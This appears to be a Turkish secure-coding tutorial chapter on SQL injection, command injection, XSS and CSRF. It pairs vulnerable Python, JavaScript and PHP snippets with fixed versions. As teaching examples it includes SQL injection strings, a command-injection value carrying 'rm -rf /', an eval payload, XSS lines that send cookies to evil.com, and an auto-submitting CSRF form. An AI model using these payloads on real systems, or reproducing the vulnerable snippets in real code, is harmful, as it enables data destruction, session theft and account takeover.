---
title: 'Enjeksiyon Saldırıları ve Savunma'
description: 'SQL injection, command injection, XSS, CSRF saldırılarının Python kod örnekleriyle analizi ve parametreli sorgu, çıktı kodlama, CSRF token ile savunma yöntemleri.'
lastmod: 2026-12-23
hero: '/img/hero/virus-ve-kotu-amacli-yazilimlar.webp'
---

Bir sabah, sitenin veritabanı boş. Loglarda tek satır var: `admin@app.com'; DROP TABLE users; --`. Bir kullanıcı, giriş formuna bu komutu yazdı. Kod, komutu veritabanına olduğu gibi gönderdi. Veritabanı da itaatle tüm kullanıcı tablosunu sildi.

**Özlü kural:** Dışarıdan gelen veri ile programın komutlarını asla aynı yerde birleştirme. Veri veri olarak, komut komut olarak kalmalı.

**Hızlı ipucu:** Kod tabanında `grep -ri "SELECT.*+\|INSERT.*+\|os.system\|eval(" .` çalıştır. Çıkan her satır, olası bir enjeksiyon noktasıdır.

OWASP (Açık Dünya Geneli Uygulama Güvenliği Projesi, İng. Open Worldwide Application Security Project) Top 10'un 2025 sürümünde enjeksiyon beşinci maddedir (A05:2025). Bu bölümde üç yaygın enjeksiyon türünü ve onlarla birlikte ele alınması gereken CSRF'yi Python kod örnekleriyle inceliyoruz (CSRF, 2025 listesinde A01 Broken Access Control altındadır): SQL enjeksiyonu (SQL injection), komut enjeksiyonu (command injection), XSS (siteler arası betik çalıştırma, İng. Cross-Site Scripting) ve CSRF (siteler arası istek sahteciliği, İng. Cross-Site Request Forgery).

## 58.1 SQL Injection

SQL injection, saldırganın veritabanına SQL kodu enjekte etmesidir. Web tarihindeki en yıkıcı açıklardan biridir. Hâlâ OWASP Top 10'dadır ve hâlâ binlerce sitede bulunur.

### Kötü Kod (Kırılgan)

```python
import sqlite3

def get_user(email):
    # DIKKAT: Bu kod güvensizdir!
    # Kullanici girisi dogrudan SQL icine string birlestirme ile yaziliyor
    query = "SELECT * FROM users WHERE email = '" + email + "'"
    conn = sqlite3.connect('app.db')
    cursor = conn.execute(query)
    return cursor.fetchone()
```

Saldırgan `email` parametresi olarak şunu gönderir:

```
admin@app.com' OR '1'='1
```

SQL sorgusu şu hale gelir:

```sql
SELECT * FROM users WHERE email = 'admin@app.com' OR '1'='1'
```

`'1'='1'` her zaman doğrudur. Bu sorgu tüm kullanıcılarla eşleşir. Buradaki kod yalnızca ilk satırı alır, o da çoğu zaman ilk açılan yönetici hesabıdır. Saldırgan `UNION` gibi eklemelerle başka tabloları da okuyabilir.

Daha kötüsü:

```
admin@app.com'; DROP TABLE users; --
```

Bu, users tablosunu siler (sürücü tek çağrıda birden fazla sorguya izin veriyorsa). Python'un `sqlite3` modülünde `execute()` tek sorgu çalıştırır, bu yüzden bu örnek orada hata verir. Buna güvenme: ilk saldırı yine de çalışır.

### Doğru Kod (Güvenli)

```python
import sqlite3

def get_user(email):
    # GUVENLI: Parameterized query kullaniyoruz
    # Soru isareti (?) bir yer tutucudur (placeholder)
    # Veritabanı, query ile parametreyi ayrı işler, enjekte edilemez
    query = "SELECT * FROM users WHERE email = ?"
    conn = sqlite3.connect('app.db')
    # Ikinci parametre olarak email'i TUPLE olarak veriyoruz
    cursor = conn.execute(query, (email,))
    return cursor.fetchone()
```

Parameterized query'de SQL metni ile veri birbirinden ayrı tutulur. SQLite gibi motorlar SQL'i önce derler, değeri sonra bağlar. psycopg2 gibi bazı sürücüler ise değeri güvenli biçimde tırnaklayıp sorguya kendisi yerleştirir. Sonuç aynıdır: parametre asla SQL kodu olarak yorumlanmaz. `email` değişkeni ne içerirse içersin, sadece bir veri olarak kabul edilir.

{{< alert level="critical" >}}
Python'da string formatlama (f-string, .format(), %) SQL sorgularında ASLA kullanılmamalıdır. Hepsi injection açığı oluşturur. String birleştirme (+) de aynı şekilde yasaktır. Veritabanı sürücüsünün parameterized query API'sini (Uygulama Programlama Arayüzü, İng. Application Programming Interface) kullan.
{{< /alert >}}

**PostgreSQL örneği (psycopg2):**

```python
import psycopg2

def get_user(email, conn):
    # psycopg2'de once cursor olustur, sonra execute yap
    # Connection.execute() sqlite3'de var ama psycopg2'de yok
    cursor = conn.cursor()
    cursor.execute(
        "SELECT id, email, name FROM users WHERE email = %s",
        (email,)  # tuple olarak ver
    )
    return cursor.fetchone()
```

### Aynı Kural Node.js ve PHP'de

Dil değişir, kural değişmez: sorgu metni ayrı, değer ayrı gider.

```javascript
// Node.js (pg)
const { rows } = await pool.query(
  'SELECT id, email, name FROM users WHERE email = $1',
  [email]
);
```

```php
<?php
// PHP (PDO)
$stmt = $pdo->prepare('SELECT id, email, name FROM users WHERE email = ?');
$stmt->execute([$email]);
$user = $stmt->fetch();
```

Node.js'te gelen değerin türünü de kontrol et (`typeof email === 'string'`). JSON gövdesinde metin yerine nesne gönderilebilir ve bazı kütüphaneler bunu beklenmedik bir sorguya çevirir. Ekrana basarken PHP'de `htmlspecialchars($ad, ENT_QUOTES, 'UTF-8')`, EJS şablonunda `<%- %>` değil `<%= %>` kullan.

{{< accordion question="ORM kullanırsam SQL injection korunur mu?" id="orm-sql" >}}
Hayır, otomatik olarak değil. Django ORM, SQLAlchemy gibi ORM'ler parameterized query kullanır ve çoğu durumda korur. AMA raw SQL yazdığında (Django'da `raw()`, SQLAlchemy'de `text()`) yine string birleştirme yaparsan injection açığı oluşur. ORM iyi bir varsayılandır ama garanti değildir; raw SQL'de aynı kurallar geçerlidir.
{{< /accordion >}}

## 58.2 Command Injection

Command injection (komut enjeksiyonu), saldırganın uygulama üzerinden işletim sistemi komutu çalıştırmasıdır. Uygulama bir sistem komutu çağırıyorsa ve kullanıcı girdisi bu komuta dahil ediliyorsa, saldırgan kendi komutunu enjekte edebilir.

### Kötü Kod (Kırılgan)

```python
import os

def ping_host(host):
    # DIKKAT: Bu kod güvensizdir!
    # os.system kullanicidan gelen veriyi isletim sistemine gonderiyor
    # Saldirgan host parametresine komut enjekte edebilir
    os.system("ping -c 1 " + host)
```

Saldırgan `host` parametresi olarak şunu gönderir:

```
google.com; rm -rf /
```

İşletim sistemi şu komutu çalıştırır:

```bash
ping -c 1 google.com; rm -rf /
```

`;` kabukta (shell) "yeni komut başla" demektir. İkinci komut (`rm -rf /`) bütün dosyaları silmeye çalışır. Bazı sistemler komutu tam bu haliyle reddeder, ama saldırganın elinde sayısız başka komut vardır: gizli anahtarlarını okur, arka kapı bırakır, sıradaki sunucuya geçer.

### Doğru Kod (Güvenli)

```python
import subprocess

def ping_host(host):
    # GUVENLI: subprocess.run kullan + shell=False
    # Argumanlari liste olarak ver, string olarak degil
    # shell=False sayesinde metin komut olarak yorumlanmaz
    # validate_host asagida: tire ile baslayan girdiyi de reddeder
    subprocess.run(
        ["ping", "-c", "1", validate_host(host)],
        shell=False,
        capture_output=True,
        text=True,
        timeout=5
    )
```

`shell=False` ile her arguman ayrı bir liste elemanı olarak işletim sistemine iletilir. `host` değişkeni ne içerirse içersin, tek bir argüman olarak kabul edilir, ayrı bir komut olarak çalışmaz. Ama bu tek başına yetmez: `-f` gibi tireyle başlayan bir değer, `ping` için bir seçenektir (argüman enjeksiyonu). Bu yüzden girdiyi de doğrula.

{{< alert level="warning" >}}
`os.system()` fonksiyonu Python'da güvenli kullanımın neredeyse imkansız olduğu bir fonksiyondur. Modern Python kodunda `os.system()` gördüğünde, bu bir güvenlik kokusudur (code smell). Yerine her zaman `subprocess.run(shell=False)` kullan.
{{< /alert >}}

**Ekstra savunma: input validation.** Host parametresinin gerçekten bir domain adı olduğunu doğrula:

```python
import re

def validate_host(host):
    # Harf veya rakamla baslar; sonra harf, rakam, nokta ve tire gelebilir
    # ; | & $ ( ) gibi karakterler ve "-f" gibi secenekler reddedilir
    # fullmatch kullan: re.match + $ sondaki satir sonunu kabul eder
    if not re.fullmatch(r'[a-zA-Z0-9][a-zA-Z0-9.-]{0,252}', host):
        raise ValueError("Gecersiz host adresi")
    return host

def ping_host(host):
    safe_host = validate_host(host)
    subprocess.run(["ping", "-c", "1", safe_host], capture_output=True, timeout=5)
```

## 58.3 XSS (Cross-Site Scripting)

XSS, saldırganın web sayfasına JavaScript kodu enjekte etmesidir. Kullanıcının tarayıcısı o kodu sayfanın parçası sanır ve çalıştırır. Çerezler (cookie) çalınabilir, oturum ele geçirilebilir, tuş vuruşları kaydedilebilir.

Üç türü vardır:

**Reflected XSS:** Kullanıcının URL'den gönderdiği veri, sayfaya yansıtılır. `https://site.com/search?q=<script>...</script>`

**Stored XSS:** Saldırganın girdiği veri veritabanına kaydedilir ve her ziyaretçiye gösterilir. Yorum alanına JavaScript yazmak gibi. En tehlikeli türdür çünkü herkesi etkiler.

**DOM-based XSS:** Sunucu değil, tarayıcıdaki JavaScript kodu kullanıcının verisini DOM'a (sayfanın tarayıcıdaki yapısı, İng. Document Object Model) yazar.

### Kötü Kod (Kırılgan)

```python
# Flask ornegi - KOTU
from flask import Flask, request

app = Flask(__name__)

@app.route('/search')
def search():
    # DIKKAT: Kullanici girisi dogrudan HTML icine yaziliyor
    # Hiçbir encode/escape yapilmiyor
    q = request.args.get('q', '')
    return f'<h1>Arama sonuclari: {q}</h1>'
```

Saldırgan URL'ye şunu yazar:

```
/search?q=<script>document.location='https://evil.com/steal?c='%2Bdocument.cookie</script>
```

`%2B`, artı işaretinin URL'deki yazılışıdır; düz `+` yazılsa sunucu onu boşluk sayar. Cookie'de `HttpOnly` bayrağı yoksa kullanıcının cookie'si saldırganın sitesine gönderilir.

### Doğru Kod (Güvenli)

**Çözüm 1: Otomatik escaping (Template engine)**

Modern template engine'ler (Jinja2, Django Templates) varsayılan olarak HTML escaping uygular:

```python
# Flask + Jinja2 - GUVENLI (otomatik escape)
from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.route('/search')
def search():
    q = request.args.get('q', '')
    # Jinja2 {{ q }} ifadesi otomatik olarak HTML encode eder
    # < becomes &lt;, > becomes &gt; vb.
    return render_template_string('<h1>Arama sonuclari: {{ q }}</h1>', q=q)
```

**Çözüm 2: Manuel escaping**

```python
import html

def render_search(q):
    # html.escape() tehlikeli karakterleri HTML entity'lerine cevirir
    # <  becomes  &lt;
    # >  becomes  &gt;
    # "  becomes  &quot;
    # &  becomes  &amp;
    safe_q = html.escape(q)
    return f'<h1>Arama sonuclari: {safe_q}</h1>'
```

**JavaScript tarafında:**

```javascript
// KOTU: innerHTML kullanici verisini raw olarak yazar
element.innerHTML = userInput  // XSS açığı!

// DOGRU: textContent kullanici verisini metin olarak yazar
element.textContent = userInput  // Guvenli

// DOGRU: DOMPurify ile sanitize et (HTML izin veriyorsan)
element.innerHTML = DOMPurify.sanitize(userInput)
```

{{< dodont >}}
+ Parameterized query kullan
+ subprocess.run(shell=False) kullan
+ Template engine'in otomatik escaping'ini açık tut
+ Input validation whitelist ile yap
- innerHTML ile kullanıcının verisini yazma
- os.system() veya shell=True kullanma
- f-string ile SQL sorgusu oluşturma
- eval() veya exec() ile kullanıcı verisi çalıştırma
{{< /dodont >}}

## 58.4 CSRF (Cross-Site Request Forgery)

CSRF, saldırganın kullanıcının haberi olmadan, kullanıcının oturumunu kullanarak sitede işlem yapmasıdır. Kullanıcı siteye giriş yapmıştır, aynı tarayıcıda saldırganın sitesini ziyaret eder. Saldırganın sitesi, kullanıcının tarayıcısından siteye istek gönderir. Tarayıcı çerezleri otomatik ekler ve site bu isteğin kullanıcıdan geldiğini sanar.

**Örnek senaryo:** Kullanıcı bankada giriş yapmıştır. Başka bir sekmede kötü niyetli bir siteye girer. O sitenin içinde gizli bir form vardır:

```html
<!-- Saldirganin sitesindeki gizli form -->
<!-- Kullanici gormez, ama tarayici bu formu bankaya gonderir -->
<form action="https://bank.com/transfer" method="POST" id="evil-form">
    <input type="hidden" name="to" value="saldirgan_hesap">
    <input type="hidden" name="amount" value="100000">
</form>
<script>document.getElementById('evil-form').submit()</script>
```

Tarayıcı bankanın cookie'sini otomatik ekler. Banka "kullanıcı kendi istedi" der ve parayı transfer eder.

### Savunma: CSRF Token

```python
# Flask ornegi - CSRF korumasi
from flask import Flask, session, request, render_template
import os
import hmac
import secrets

app = Flask(__name__)
app.secret_key = os.environ['FLASK_SECRET_KEY']  # Kodda DEGIL, environment variable'da

@app.route('/transfer', methods=['GET'])
def transfer_form():
    # Token'i oturum basina bir kez uret, forma gom
    if 'csrf_token' not in session:
        session['csrf_token'] = secrets.token_urlsafe(32)
    return render_template('transfer.html', csrf_token=session['csrf_token'])

@app.route('/transfer', methods=['POST'])
def transfer():
    # 1. CSRF token kontrol et (sabit sureli karsilastirma - timing attack onlemi)
    token = session.get('csrf_token')
    form_token = request.form.get('csrf_token', '')

    # Oturumda token yoksa REDDET: iki bos degerin karsilastirmasi True doner
    if not token or not hmac.compare_digest(token.encode(), form_token.encode()):
        return "CSRF token gecersiz", 403
    
    # 2. Islemi gerceklestir
    do_transfer(request.form['to'], request.form['amount'])
    return "Transfer basarili"
```

Forma CSRF token eklenir:

```html
<form action="/transfer" method="POST">
    <!-- Her oturum icin benzersiz, rastgele token -->
    <!-- Saldirgan bu token'i bilemez -->
    <input type="hidden" name="csrf_token" value="{{ csrf_token }}">
    <input name="to" placeholder="Alıcı hesap">
    <input name="amount" placeholder="Tutar">
    <button type="submit">Gönder</button>
</form>
```

**Ek savunma: SameSite cookie:**

```python
# Cookie'yi SameSite=Lax ile set et
# Baska siteden gelen POST ve gomulu isteklerde cookie gitmez.
# Linke tiklayarak acilan GET isteklerinde gider: GET ile veri degistirme
response.set_cookie(
    'session',
    session_id,
    httponly=True,     # JavaScript erisemesin
    secure=True,       # Sadece HTTPS
    samesite='Lax'     # Baska siteden gelen POST'ta cookie gonderme
)
```

{{< alert level="tip" >}}
Django, CSRF korumasını yeni projelerde açık getirir. Flask'ta Flask-WTF kur ve `CSRFProtect(app)` ile tüm uygulamada aç. Çerçevenin kendi CSRF korumasını kullan, kendi çözümünü yazma. Önemli olan: framework'ün CSRF korumasını kapatmamak.
{{< /alert >}}

## 58.5 Input Validation ve Output Encoding

Tüm enjeksiyon türlerinin kök nedeni (root cause) aynıdır: program, veriyi komuttan ayıramaz. Bu sorunu iki katmanda çözersin:

### Input Validation (Giriş Doğrulama)

Dışarıdan gelen her veriyi, beklenen formata uyması için doğrula. "Kullanıcı adı sadece harf ve rakam içerebilir" gibi bir kural koy ve uymayan veriyi reddet.

```python
import re
from datetime import datetime

def validate_email(email):
    """Email formatini dogrula"""
    pattern = r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}'
    if not re.fullmatch(pattern, email):
        raise ValueError("Gecersiz email formati")
    return email

def validate_age(age_str):
    """Yas degerini dogrula"""
    try:
        age = int(age_str)
    except ValueError:
        raise ValueError("Yas bir sayi olmali")
    
    if age < 0 or age > 150:
        raise ValueError("Yas 0-150 arasinda olmali")
    return age

def validate_date(date_str):
    """Tarih formatini dogrula (YYYY-MM-DD)"""
    try:
        return datetime.strptime(date_str, '%Y-%m-%d')
    except ValueError:
        raise ValueError("Tarih YYYY-MM-DD formatinda olmali")
```

**Kural: Beyaz liste (whitelist) yaklaşımı.** Hangi karakterlerin izinli olduğunu tanımla, diğerlerini reddet. "Hangi karakterleri yasaklayayım?" yaklaşımı (kara liste, blacklist) her zaman delik bırakır. Çünkü saldırgan, senin aklına gelmeyen bir karakter bulur.

### Output Encoding (Çıkış Kodlaması)

Veriyi nereye yazacağına göre farklı encode et. HTML'e yazarken HTML encode, SQL'e yazarken parameterized query, komut satırına yazarken argüman listesi:

```python
import html
import json

# HTML'e yazarken: HTML entity encode
def render_in_html(user_input):
    return html.escape(user_input)

# <script> icine gomerken: JSON encode + < > & kacisi
def render_in_js(user_input):
    # json.dumps tek basina YETMEZ: "</script>" metnini oldugu gibi birakir
    # Jinja2 kullaniyorsan bunun yerine {{ deger|tojson }} yaz
    return (json.dumps(user_input)
            .replace('<', '\\u003c')
            .replace('>', '\\u003e')
            .replace('&', '\\u0026'))

# URL'e yazarken: URL encode
from urllib.parse import quote
def render_in_url(user_input):
    return quote(user_input, safe='')
```

{{< alert level="info" >}}
Hangi encode'un kullanılacağı, verinin nereye gideceğine bağlıdır. HTML sayfasına giden veri HTML encode, sayfadaki `<script>` içine giden veri JSON encode ve `<`, `>`, `&` kaçışı (Jinja2'de `|tojson`), URL parametresine giden veri URL encode edilir. Yanlış encode, yanlış koruma demektir.
{{< /alert >}}

{{< accordion question="eval() ve exec() neden tehlikeli?" id="eval-danger" >}}
Python'da `eval()` ve `exec()` fonksiyonları string'i Python kodu olarak çalıştırır. Eğer bu string'in içinde kullanıcıdan gelen veri varsa, saldırgan Python kodu enjekte eder. `eval("__import__('os').system('rm -rf /')")` tek satırda sisteminde komut çalıştırır. Altın kural: kullanıcı verisini ASLA eval() veya exec() fonksiyonuna verme. Hiçbir input validation bunu güvenli hale getiremez.
{{< /accordion >}}

{{< accordion question="ORM kullanırsam SQL injection biter mi?" id="orm-again" >}}
ORM (Django ORM, SQLAlchemy) parameterized query kullandığı için çoğu durumda korur. Ama iki istisna var: 1) `raw()` veya `text()` ile ham SQL yazarsan ve string birleştirme yaparsan açık oluşur. 2) ORM'nin `extra()` veya `filter()` metodlarında bazı edge case'lerde injection olabilir. Kural: ORM kullan ama ham SQL'den kaçın. Kaçınılamazsa parameterized query kullan.
{{< /accordion >}}

{{< scenario label="Senaryo: Stored XSS ile Oturum Çalma" >}}
Bir e-ticaret sitesinde ürün yorumları var. Kullanıcılar yorum yazabiliyor. Saldırgan, yorum alanına şunu yazıyor: `<script>fetch('https://evil.com/steal?cookie='+document.cookie)</script>`. Site bu yorumu encode etmeden veritabanına kaydediyor ve diğer kullanıcılara gösteriyor. Her yorumu gören kullanıcının tarayıcısı bu JavaScript'i çalıştırıyor. Session cookie'de `HttpOnly` bayrağı da olmadığı için cookie saldırganın sunucusuna gidiyor. Saldırgan bu cookie ile kullanıcının hesabına giriş yapıyor. Çözüm: template engine'in otomatik escaping'i açık olmalıydı. Ya da yorum render edilirken `html.escape()` uygulanmalıydı. Stored XSS, tek bir enjeksiyonla binlerce kullanıcıyı etkileyen en tehlikeli XSS türüdür.
{{< /scenario >}}

{{< checklist title="Enjeksiyon Savunma Kontrol Listesi" >}}
- SQL sorgularında string birleştirme yok, parametreli sorgu (parameterized query) var
- os.system() yok, subprocess.run(shell=False) ve girdi doğrulama var
- Template engine otomatik escaping açık
- JavaScript tarafında innerHTML yok, textContent var
- Her formda CSRF token var
- Cookie'lerde SameSite=Lax veya Strict var
- eval() ve exec() kullanılmıyor
- Girdi doğrulama (input validation) beyaz liste yaklaşımıyla yapılıyor
- Çıktı kodlama (output encoding) hedef bağlama göre doğru yapılıyor
{{< /checklist >}}

**Gerçek olay:** Ekim 2015'te saldırganlar, İngiliz telekom şirketi TalkTalk'ın yıllar önce satın aldığı bir işletmeden kalan eski web sayfalarına SQL injection ile sızdı. 156.959 müşterinin kişisel verisine ulaştılar, bunların 15.656'sında banka hesap bilgisi de vardı. İngiltere veri koruma kurumu ICO 400.000 sterlin ceza kesti ve bu saldırının önleminin yıllardır bilindiğini vurguladı. Ders: unutulan sayfa da saldırı yüzeyidir (attack surface). İnternette neyin açık olduğunu bil, hepsini test et.

**Benzetme:** Enjeksiyon, bir garsona sipariş verirken "ayrıca kasaya gidip bana 1000 TL ver" cümlesini siparişin içine gizlemektir. Garson iki talimatı tek bir sipariş sanar ve ikisini de uygular. Parametreli sorgu, garsona "bu kelimeler sipariş değil, sadece not" diye ayrı bir kağıda yazmayı öğretmektir.

## İlgili Bölümler

- [Güvenli Kodlama Temelleri](/tr/guvenli-kodlama-temelleri/)
- [Kimlik Doğrulama ve Oturum Yönetimi](/tr/kimlik-dogrulama-ve-yetkilendirme/)
- [Erişim Kontrolü ve API Güvenliği](/tr/erisim-kontrolu-ve-api-guvenligi/)
- [Tehdit Modelleme Çerçeveleri](/tr/tehdit-modelleme-cerceveleri/)
- [Dosya Yükleme ve Dış Veri](/tr/dosya-yukleme-ve-dis-veri/)
